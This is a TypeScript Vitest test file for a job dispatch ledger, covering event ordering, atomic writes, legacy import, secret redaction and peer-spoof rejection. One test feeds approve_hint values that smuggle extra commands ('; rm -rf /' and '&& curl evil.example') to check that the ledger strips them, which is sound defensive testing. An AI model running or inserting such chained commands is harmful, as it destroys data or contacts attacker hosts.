import { existsSync, mkdtempSync, readFileSync, readdirSync, rmSync, writeFileSync } from "node:fs"
import { tmpdir } from "node:os"
import { join } from "node:path"
import { afterEach, describe, expect, it } from "vitest"
import { FileDispatchLedger } from "../../../src/jobs/dispatch-ledger.js"

const dirs: string[] = []

function makeStateDir(): string {
  const dir = mkdtempSync(join(tmpdir(), "aibr-ledger-"))
  dirs.push(dir)
  return dir
}

afterEach(() => {
  for (const dir of dirs.splice(0)) rmSync(dir, { recursive: true, force: true })
})

describe("FileDispatchLedger", () => {
  it("records, retrieves, filters, and persists dispatches across reloads", async () => {
    const dir = makeStateDir()
    const ledger = new FileDispatchLedger(dir)
    await ledger.recordDispatch({
      job_id: "job_1",
      peer: "worker-a",
      project: "proj",
      capability: "investigate",
      orchestrator_session_id: "sess-1",
      at: "2026-12-25T10:00:00.000Z",
    })
    await ledger.recordDispatch({
      job_id: "job_2",
      peer: "worker-b",
      orchestrator_session_id: "sess-2",
      at: "2026-12-25T11:00:00.000Z",
    })
    await ledger.markRead("job_1")

    const reloaded = new FileDispatchLedger(dir)
    expect((await reloaded.get("job_1"))?.read).toBe(true)
    expect((await reloaded.list()).map((e) => e.job_id)).toEqual(["job_2", "job_1"])
    expect((await reloaded.list({ unreadOnly: true })).map((e) => e.job_id)).toEqual(["job_2"])
    expect((await reloaded.list({ peer: "worker-a" })).map((e) => e.job_id)).toEqual(["job_1"])
    expect((await reloaded.list({ orchestratorSessionId: "sess-1" })).map((e) => e.job_id)).toEqual(["job_1"])
    expect((await reloaded.list({ limit: 1 })).map((e) => e.job_id)).toEqual(["job_2"])
  })

  it("applies events in order, rejects stale/duplicate seq, and marks attention states unread", async () => {
    const dir = makeStateDir()
    const ledger = new FileDispatchLedger(dir)
    await ledger.recordDispatch({ job_id: "job_1", peer: "w1", at: "2026-12-25T10:00:00.000Z" })
    await ledger.markRead("job_1")

    const first = await ledger.applyEvent({ job_id: "job_1", seq: 2, status: "running", occurred_at: "2026-12-25T10:01:00.000Z" })
    expect(first.applied).toBe(true)
    expect(first.entry?.last_event_seq).toBe(2)
    expect(first.entry?.read).toBe(true)

    const dup = await ledger.applyEvent({ job_id: "job_1", seq: 2, status: "failed", occurred_at: "2026-12-25T10:02:00.000Z" })
    expect(dup.applied).toBe(false)
    expect(dup.entry?.last_status).toBe("running")

    const stale = await ledger.applyEvent({ job_id: "job_1", seq: 1, status: "accepted", occurred_at: "2026-12-25T10:03:00.000Z" })
    expect(stale.applied).toBe(false)
    expect(stale.entry?.last_status).toBe("running")

    const approval = await ledger.applyEvent({ job_id: "job_1", seq: 3, status: "awaiting_approval", occurred_at: "2026-12-25T10:04:00.000Z" })
    expect(approval.applied).toBe(true)
    expect(approval.entry?.read).toBe(false)

    await ledger.markRead("job_1")
    const done = await ledger.applyEvent({ job_id: "job_1", seq: 4, status: "completed", occurred_at: "2026-12-25T10:05:00.000Z" })
    expect(done.applied).toBe(true)
    expect(done.entry?.read).toBe(false)

    expect((await ledger.applyEvent({ job_id: "missing", seq: 1, status: "running" })).applied).toBe(false)
  })

  it("applies reports (creating an entry if absent) and redacts secrets", async () => {
    const dir = makeStateDir()
    const ledger = new FileDispatchLedger(dir)
    const entry = await ledger.applyReport({
      job_id: "job_rep",
      peer: "w1",
      status: "completed",
      summary: "ok token=sk-1234567890abcdefghijklmnop",
      findings: [{ severity: "low", title: "t", details: "d", reproduction: "r" }],
      artifacts: [{ type: "log", path: "/tmp/a.log" }],
      started_at: "2026-12-25T10:00:00.000Z",
      completed_at: "2026-12-25T10:01:00.000Z",
      sha: "abc123",
    })
    expect(entry.last_status).toBe("completed")
    expect(entry.read).toBe(false)
    expect(entry.last_report?.summary).not.toContain("sk-1234567890abcdefghijklmnop")
    expect(entry.last_report?.sha).toBe("abc123")
  })

  it("marks non-terminal jobs worker_lost and ignores terminal jobs", async () => {
    const dir = makeStateDir()
    const ledger = new FileDispatchLedger(dir)
    await ledger.recordDispatch({ job_id: "live", peer: "w1", status: "running" })
    await ledger.markRead("live")
    await ledger.recordDispatch({ job_id: "done", peer: "w1", status: "completed" })
    await ledger.markRead("done")

    const lost = await ledger.markWorkerLost("live", "2026-12-25T12:00:00.000Z")
    expect(lost?.last_status).toBe("worker_lost")
    expect(lost?.read).toBe(false)

    const untouched = await ledger.markWorkerLost("done", "2026-12-25T12:00:00.000Z")
    expect(untouched?.last_status).toBe("completed")
    expect(untouched?.read).toBe(true)

    expect(await ledger.markWorkerLost("missing")).toBeUndefined()
  })

  it("writes atomically, preserves prior file on rename failure, and recovers from corrupt ledger", async () => {
    const dir = makeStateDir()
    const filePath = join(dir, "dispatch-ledger.json")
    const ledger = new FileDispatchLedger(dir)
    await ledger.recordDispatch({ job_id: "job_1", peer: "w1", at: "2026-12-25T10:00:00.000Z" })
    expect(readdirSync(dir).filter((f) => f.endsWith(".tmp"))).toEqual([])
    const before = readFileSync(filePath, "utf8")

    const failing = new FileDispatchLedger(dir, {
      fs: {
        rename: async () => {
          throw new Error("simulated rename failure")
        },
      },
    })
    await expect(failing.recordDispatch({ job_id: "job_2", peer: "w1" })).rejects.toThrow("simulated rename failure")
    expect(readFileSync(filePath, "utf8")).toBe(before)
    expect(readdirSync(dir).filter((f) => f.endsWith(".tmp"))).toEqual([])

    writeFileSync(filePath, "{not-json")
    const warnings: string[] = []
    const recovered = new FileDispatchLedger(dir, { onUnreadable: (f, r) => warnings.push(`${f}:${r}`) })
    expect(await recovered.list()).toEqual([])
    expect(warnings.length).toBe(1)
    expect(existsSync(`${filePath}.unreadable`)).toBe(true)
  })

  it("performs one-time legacy mcp-jobs.json import without overwriting existing entries", async () => {
    const dir = makeStateDir()
    const legacyPath = join(dir, "mcp-jobs.json")
    writeFileSync(
      join(dir, "dispatch-ledger.json"),
      JSON.stringify({
        version: 1,
        entries: [
          {
            job_id: "existing",
            peer: "new-peer",
            last_status: "running",
            last_event_seq: 3,
            read: false,
            dispatched_at: "2026-12-25T10:00:00.000Z",
            updated_at: "2026-12-25T10:01:00.000Z",
          },
        ],
      }),
    )
    writeFileSync(
      legacyPath,
      JSON.stringify([
        { job_id: "existing", target: "old-peer", at: "2026-12-24T10:00:00.000Z" },
        { job_id: "legacy_1", target: "worker-x", at: "2026-12-24T11:00:00.000Z" },
      ]),
    )

    const ledger = new FileDispatchLedger(dir)
    const existing = await ledger.get("existing")
    expect(existing?.peer).toBe("new-peer")
    expect(existing?.last_event_seq).toBe(3)
    const imported = await ledger.get("legacy_1")
    expect(imported).toMatchObject({ job_id: "legacy_1", peer: "worker-x", last_status: "unknown", last_event_seq: 0, read: true })
    expect(existsSync(legacyPath)).toBe(false)
    expect(existsSync(`${legacyPath}.imported`)).toBe(true)

    const corruptDir = makeStateDir()
    writeFileSync(join(corruptDir, "mcp-jobs.json"), "not json")
    const corruptWarnings: string[] = []
    const corruptLedger = new FileDispatchLedger(corruptDir, { onUnreadable: (f, r) => corruptWarnings.push(`${f}:${r}`) })
    expect(await corruptLedger.list()).toEqual([])
    expect(corruptWarnings.length).toBe(1)
  })

  it("refreshes from disk so separate instances (aibr mcp and aibr serve) stay in sync", async () => {
    const dir = makeStateDir()
    const mcpLedger = new FileDispatchLedger(dir)
    const serveLedger = new FileDispatchLedger(dir)

    await mcpLedger.recordDispatch({
      job_id: "j1",
      peer: "w1",
      project: "/app",
      capability: "testing",
      orchestrator_session_id: "s1",
      at: "2026-12-26T10:00:00.000Z",
    })
    await serveLedger.applyReport({
      job_id: "j1",
      peer: "w1",
      status: "completed",
      summary: "done",
      findings: [],
      artifacts: [],
      started_at: "2026-12-26T10:00:00.000Z",
      completed_at: "2026-12-26T10:01:00.000Z",
    })

    const observed = await mcpLedger.get("j1")
    expect(observed?.last_status).toBe("completed")
    expect(observed?.last_report?.summary).toBe("done")
    expect(observed?.project).toBe("/app")
    expect(observed?.orchestrator_session_id).toBe("s1")
    expect(observed?.read).toBe(false)

    expect(await mcpLedger.markRead("j1")).toBe(true)
    expect((await serveLedger.get("j1"))?.read).toBe(true)
  })

  it("rejects negative seq, blocks seq=0 poll fallback after pushed events, and clears stale error", async () => {
    const dir = makeStateDir()
    const ledger = new FileDispatchLedger(dir)
    await ledger.recordDispatch({ job_id: "j1", peer: "w1", status: "accepted", at: "2026-12-26T10:00:00.000Z" })

    const neg = await ledger.applyEvent({ job_id: "j1", seq: -1, status: "running" })
    expect(neg.applied).toBe(false)
    expect(neg.entry?.last_status).toBe("accepted")

    // seq=0 poll fallback allowed before any pushed event.
    const poll1 = await ledger.applyEvent({
      job_id: "j1",
      seq: 0,
      status: "blocked",
      error: "waiting token=sk-1234567890abcdefghijklmnop " + "x".repeat(2500),
      approve_hint: "aibr approve j1 " + "y".repeat(600),
      summary: "summary token=sk-1234567890abcdefghijklmnop " + "z".repeat(4500),
      occurred_at: "2026-12-26T10:00:30.000Z",
    })
    expect(poll1.applied).toBe(true)
    expect(poll1.entry?.error).not.toContain("sk-1234567890abcdefghijklmnop")
    expect(poll1.entry?.error?.length).toBeLessThanOrEqual(2000)
    expect(poll1.entry?.approve_hint).toBeUndefined()
    expect(poll1.entry?.last_event_summary).not.toContain("sk-1234567890abcdefghijklmnop")
    expect(poll1.entry?.last_event_summary?.length).toBeLessThanOrEqual(4096)

    // Pushed event clears stale error when transitioning to non-error status.
    const running = await ledger.applyEvent({ job_id: "j1", seq: 1, status: "running", occurred_at: "2026-12-26T10:01:00.000Z" })
    expect(running.applied).toBe(true)
    expect(running.entry?.error).toBeUndefined()
    expect(running.entry?.last_event_seq).toBe(1)

    // Once last_event_seq > 0, seq=0 poll fallback is rejected.
    const poll2 = await ledger.applyEvent({ job_id: "j1", seq: 0, status: "completed", occurred_at: "2026-12-26T10:02:00.000Z" })
    expect(poll2.applied).toBe(false)
    expect(poll2.entry?.last_status).toBe("running")
  })

  it("enforces terminal non-regression ('end once') while allowing same-terminal handoff attachment", async () => {
    const dir = makeStateDir()
    const ledger = new FileDispatchLedger(dir)
    await ledger.recordDispatch({ job_id: "j1", peer: "w1", status: "running", at: "2026-12-26T10:00:00.000Z" })
    const done = await ledger.applyEvent({ job_id: "j1", seq: 2, status: "completed", occurred_at: "2026-12-26T10:01:00.000Z" })
    expect(done.applied).toBe(true)
    await ledger.markRead("j1")

    // Terminal -> non-terminal rejected.
    const toRun = await ledger.applyEvent({ job_id: "j1", seq: 3, status: "running" })
    expect(toRun.applied).toBe(false)
    expect(toRun.entry?.last_status).toBe("completed")
    expect(toRun.entry?.last_event_seq).toBe(2)

    // Terminal -> different terminal rejected.
    const toFail = await ledger.applyEvent({ job_id: "j1", seq: 4, status: "failed", error: "late error" })
    expect(toFail.applied).toBe(false)
    expect(toFail.entry?.last_status).toBe("completed")
    expect(toFail.entry?.error).toBeUndefined()
    expect(toFail.entry?.read).toBe(true)

    // Handoff with different status rejected.
    const badHandoff = await ledger.applyEvent({
      job_id: "j1",
      seq: 5,
      kind: "handoff",
      status: "failed",
      handoff: { summary: "wrong status", outcome: "failed" },
    })
    expect(badHandoff.applied).toBe(false)

    // Handoff with same terminal status and higher seq attaches redacted handoff without flipping read.
    const goodHandoff = await ledger.applyEvent({
      job_id: "j1",
      seq: 5,
      kind: "handoff",
      status: "completed",
      occurred_at: "2026-12-26T10:02:00.000Z",
      handoff: {
        summary: "done token=sk-1234567890abcdefghijklmnop",
        outcome: "completed",
        sha: "0123456789abcdef0123456789abcdef01234567",
        findings_count: 2,
        artifacts: [{ type: "log", path: "out.log" }],
      },
    })
    expect(goodHandoff.applied).toBe(true)
    expect(goodHandoff.entry?.last_event_seq).toBe(5)
    expect(goodHandoff.entry?.read).toBe(true)
    expect(goodHandoff.entry?.last_handoff?.summary).not.toContain("sk-1234567890abcdefghijklmnop")
    expect(goodHandoff.entry?.last_handoff?.findings_count).toBe(2)

    // Duplicate handoff seq rejected.
    const dupHandoff = await ledger.applyEvent({
      job_id: "j1",
      seq: 5,
      kind: "handoff",
      status: "completed",
      handoff: { summary: "dup", outcome: "completed" },
    })
    expect(dupHandoff.applied).toBe(false)
  })

  it("handles applyReport after pushed terminal event, idempotent duplicates, and terminal conflict", async () => {
    const dir = makeStateDir()
    const ledger = new FileDispatchLedger(dir)
    const baseReport = {
      job_id: "j1",
      peer: "w1",
      status: "completed" as const,
      summary: "all green token=sk-1234567890abcdefghijklmnop",
      findings: [],
      artifacts: [],
      started_at: "2026-12-26T10:00:00.000Z",
      completed_at: "2026-12-26T10:01:00.000Z",
    }

    // Worker pushes terminal event first, then sends /report -> must attach last_report and set read=false.
    await ledger.recordDispatch({ job_id: "j1", peer: "w1", status: "running", at: "2026-12-26T10:00:00.000Z" })
    await ledger.applyEvent({ job_id: "j1", seq: 2, status: "completed", occurred_at: "2026-12-26T10:00:50.000Z" })
    await ledger.markRead("j1")

    const attached = await ledger.applyReport(baseReport)
    expect(attached.last_status).toBe("completed")
    expect(attached.last_report?.summary).not.toContain("sk-1234567890abcdefghijklmnop")
    expect(attached.read).toBe(false)

    // Duplicate report with same status and same redacted summary preserves read=true.
    await ledger.markRead("j1")
    const dup = await ledger.applyReport(baseReport)
    expect(dup.read).toBe(true)

    // Conflicting terminal report preserves original last_status and last_report.
    const conflict = await ledger.applyReport({ ...baseReport, status: "failed", summary: "late failure" })
    expect(conflict.last_status).toBe("completed")
    expect(conflict.last_report?.status).toBe("completed")
    expect(conflict.read).toBe(true)

    // worker_lost entry rejects a conflicting completed report without attaching last_report.
    await ledger.recordDispatch({ job_id: "j2", peer: "w1", status: "running", at: "2026-12-26T10:00:00.000Z" })
    await ledger.markWorkerLostTransition("j2", "2026-12-26T10:10:00.000Z")
    await ledger.markRead("j2")
    const lateReport = await ledger.applyReportChecked({ ...baseReport, job_id: "j2" })
    expect(lateReport.applied).toBe(false)
    expect(lateReport.entry.last_status).toBe("worker_lost")
    expect(lateReport.entry.last_report).toBeUndefined()
    expect(lateReport.entry.read).toBe(true)
  })

  it("rejects cross-peer spoof, conflicting/mutable terminal reports, and malicious approve_hint", async () => {
    const dir = makeStateDir()
    const ledger = new FileDispatchLedger(dir)
    await ledger.recordDispatch({ job_id: "j_peer", peer: "worker-a", status: "running", at: "2026-12-26T10:00:00.000Z" })

    const spoofEvent = await ledger.applyEvent({
      job_id: "j_peer",
      peer: "worker-b",
      seq: 1,
      status: "failed",
      approve_hint: "aibr approve j_peer; rm -rf /",
    })
    expect(spoofEvent.applied).toBe(false)
    expect(spoofEvent.mismatch).toBe(true)
    expect(spoofEvent.entry?.last_status).toBe("running")
    expect((await ledger.get("j_peer"))?.last_status).toBe("running")

    const badHint = await ledger.applyEvent({
      job_id: "j_peer",
      peer: "worker-a",
      seq: 1,
      status: "awaiting_approval",
      approve_hint: "aibr approve j_peer && curl evil.example",
    })
    expect(badHint.applied).toBe(true)
    expect(badHint.entry?.approve_hint).toBeUndefined()

    const goodHint = await ledger.applyEvent({
      job_id: "j_peer",
      peer: "worker-a",
      seq: 2,
      status: "awaiting_approval",
      approve_hint: "aibr approve j_peer --profile prod-1",
    })
    expect(goodHint.applied).toBe(true)
    expect(goodHint.entry?.approve_hint).toBe("aibr approve j_peer --profile prod-1")

    const baseReport = {
      job_id: "j_peer",
      peer: "worker-a",
      status: "completed" as const,
      summary: "original report",
      findings: [],
      artifacts: [],
      started_at: "2026-12-26T10:00:00.000Z",
      completed_at: "2026-12-26T10:01:00.000Z",
    }

    const spoofReport = await ledger.applyReportChecked({ ...baseReport, peer: "worker-b" })
    expect(spoofReport.applied).toBe(false)
    expect(spoofReport.mismatch).toBe(true)
    expect((await ledger.get("j_peer"))?.last_status).toBe("awaiting_approval")

    const accepted = await ledger.applyReportChecked(baseReport)
    expect(accepted.applied).toBe(true)
    expect(accepted.created).toBe(false)
    await ledger.markRead("j_peer")

    const mutated = await ledger.applyReportChecked({ ...baseReport, summary: "rewritten summary" })
    expect(mutated.applied).toBe(false)
    expect(mutated.entry.last_report?.summary).toBe("original report")
    expect(mutated.entry.read).toBe(true)

    const unsolicited = await ledger.applyReportChecked({ ...baseReport, job_id: "j_unsolicited" })
    expect(unsolicited.applied).toBe(true)
    expect(unsolicited.created).toBe(true)
  })

  it("does not quarantine ledger on transient I/O error and supports listReadOnly + stale lock recovery", async () => {
    const dir = makeStateDir()
    const filePath = join(dir, "dispatch-ledger.json")
    const ledger = new FileDispatchLedger(dir)
    await ledger.recordDispatch({ job_id: "j1", peer: "w1", at: "2026-12-26T10:00:00.000Z" })

    const warnings: string[] = []
    const busyLedger = new FileDispatchLedger(dir, {
      onUnreadable: (f, r) => warnings.push(`${f}:${r}`),
      fs: {
        readFile: async () => {
          const err = new Error("busy") as NodeJS.ErrnoException
          err.code = "EBUSY"
          throw err
        },
      },
    })
    await expect(busyLedger.get("j1")).rejects.toThrow("busy")
    expect(warnings).toEqual([])
    expect(existsSync(`${filePath}.unreadable`)).toBe(false)
    expect(existsSync(filePath)).toBe(true)

    // listReadOnly on missing dir must not create dir or files.
    const absentDir = join(dir, "never-created")
    const readOnlyLedger = new FileDispatchLedger(absentDir)
    expect(await readOnlyLedger.listReadOnly()).toEqual([])
    expect(existsSync(absentDir)).toBe(false)

    // Stale lockfile (>5s old) is reclaimed and unlinked after commit.
    const lockPath = `${filePath}.lock`
    writeFileSync(lockPath, "99999:stale")
    const past = new Date(Date.now() - 10_000)
    const { utimesSync } = await import("node:fs")
    utimesSync(lockPath, past, past)
    await ledger.recordDispatch({ job_id: "j2", peer: "w1", at: "2026-12-26T10:01:00.000Z" })
    expect(existsSync(lockPath)).toBe(false)
    expect((await ledger.get("j2"))?.job_id).toBe("j2")
  })

  it("markWorkerLostTransition only transitions accepted, session_created, and running", async () => {
    const dir = makeStateDir()
    const ledger = new FileDispatchLedger(dir)
    const eligible = ["accepted", "session_created", "running"] as const
    const ineligible = ["received", "awaiting_approval", "blocked", "reporting", "completed", "failed", "timed_out", "callback_failed", "worker_lost", "unknown"] as const

    for (const status of eligible) {
      await ledger.recordDispatch({ job_id: `e_${status}`, peer: "w1", status, at: "2026-12-26T10:00:00.000Z" })
      await ledger.markRead(`e_${status}`)
      const res = await ledger.markWorkerLostTransition(`e_${status}`, "2026-12-26T10:10:00.000Z")
      expect(res.transitioned).toBe(true)
      expect(res.entry?.last_status).toBe("worker_lost")
      expect(res.entry?.error).toBe("worker lost")
      expect(res.entry?.read).toBe(false)

      // Calling a second time is a no-op.
      const second = await ledger.markWorkerLostTransition(`e_${status}`, "2026-12-26T10:11:00.000Z")
      expect(second.transitioned).toBe(false)
    }

    for (const status of ineligible) {
      await ledger.recordDispatch({ job_id: `i_${status}`, peer: "w1", status, at: "2026-12-26T10:00:00.000Z" })
      const res = await ledger.markWorkerLostTransition(`i_${status}`, "2026-12-26T10:10:00.000Z")
      expect(res.transitioned).toBe(false)
      expect(res.entry?.last_status).toBe(status)
    }

    expect(await ledger.markWorkerLostTransition("missing")).toEqual({ transitioned: false })
  })
})
